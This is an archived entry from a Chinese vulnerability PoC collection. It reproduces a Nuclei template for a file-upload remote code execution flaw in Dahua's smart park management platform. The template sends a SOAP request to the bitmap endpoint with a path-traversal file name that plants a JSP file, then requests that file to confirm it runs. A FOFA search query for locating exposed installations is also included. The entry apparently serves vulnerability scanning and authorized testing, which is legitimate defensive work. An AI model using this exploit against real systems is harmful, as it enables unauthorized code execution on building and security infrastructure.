---
title: 'dahua-bitmap-fileupload: Dahua Bitmap - File Upload Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Dahua Bitmap
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-bitmap-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/t1FIeV9QS95bKL-fZexyxhucRZowBcRgKYYIKOthQl8wJn3XQ8CY1jX0dUVyDiL-RBqdfZ9-Ue-Pxzmxayl0UIdGmrQ7lC3JO_sn2PVkwDGJQUKpAVRJ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-bitmap-fileupload.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-7309
- https://www.vulncheck.com/advisories/dahua-smart-park-integrated-management-platform-front-end-arbitrary-file-upload
- https://github.com/tequilasunsh1ne/dahua_bitmap_fileupload
- https://developer.aliyun.com/article/1333161
- https://support.dahuatech.com/bulletin/info?IsDpValue=hJVIA5%2BGjY24RaJ%2FIGLBoTg6hGbLYAQKuf5hnmPaK9M%3D
- https://s4e.io/tools/dahua-bitmap-remote-code-execution
---

# dahua-bitmap-fileupload: Dahua Bitmap - File Upload Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/t1FIeV9QS95bKL-fZexyxhucRZowBcRgKYYIKOthQl8wJn3XQ8CY1jX0dUVyDiL-RBqdfZ9-Ue-Pxzmxayl0UIdGmrQ7lC3JO_sn2PVkwDGJQUKpAVRJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua Bitmap
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: dahua-bitmap-fileupload

info:
  name: Dahua Bitmap - File Upload Remote Code Execution
  author: DhiyaneshDK
  severity: critical
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0bitmap%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 2
    fofa-query: "app=\"dahua-智慧园区综合管理平台\""
  tags: dahua,file-upload,rce,intrusive,vuln
variables:
  rand_str: "{{randstr}}"
  cmd: "{{base64(to_lower(rand_text_alpha(6)))}}"

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /emap/webservice/gis/soap/bitmap HTTP/1.1
        Hostname: {{Hostname}}
        Content-Type: "text/xml; charset=utf-8"

        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:res="http://response.webservice.bitmap.mapbiz.emap.dahuatech.com/">
            <soapenv:Header/>
                <soapenv:Body>
                        <res:uploadPicFile>
                            <arg0>
                            <picPath>/../{{rand_str}}.jsp</picPath>
                            </arg0>
                            <arg1>{{cmd}}</arg1>
                        </res:uploadPicFile>
                </soapenv:Body>
        </soapenv:Envelope>

    matchers:
      - type: word
        internal: true
        words:
          - '<soap:Envelope'

  - raw:
      - |
        GET /upload/{{rand_str}}.jsp HTTP/1.1
        Hostname: {{Hostname}}

    matchers:
      - type: word
        words:
          - '{{base64_decode(cmd)}}'
# digest: 4a0a00473045022100b2dfb3dc8594a9e0fadd2918da16a4cf5c28acbd10d2b77493e92ddf7b3c69520220264fdb09f68ee61f2b8ec3bef31944367eeb0c535b4f8973ac1d72aa08f468b0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dahua-bitmap-fileupload-dahua-bitmap-file-upload-remote-code-execution.yaml`](../../pocs/2025/2025_dahua-bitmap-fileupload-dahua-bitmap-file-upload-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-bitmap-fileupload.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-7309
- https://www.vulncheck.com/advisories/dahua-smart-park-integrated-management-platform-front-end-arbitrary-file-upload
- https://github.com/tequilasunsh1ne/dahua_bitmap_fileupload
- https://developer.aliyun.com/article/1333161
- https://support.dahuatech.com/bulletin/info?IsDpValue=hJVIA5%2BGjY24RaJ%2FIGLBoTg6hGbLYAQKuf5hnmPaK9M%3D
- https://s4e.io/tools/dahua-bitmap-remote-code-execution
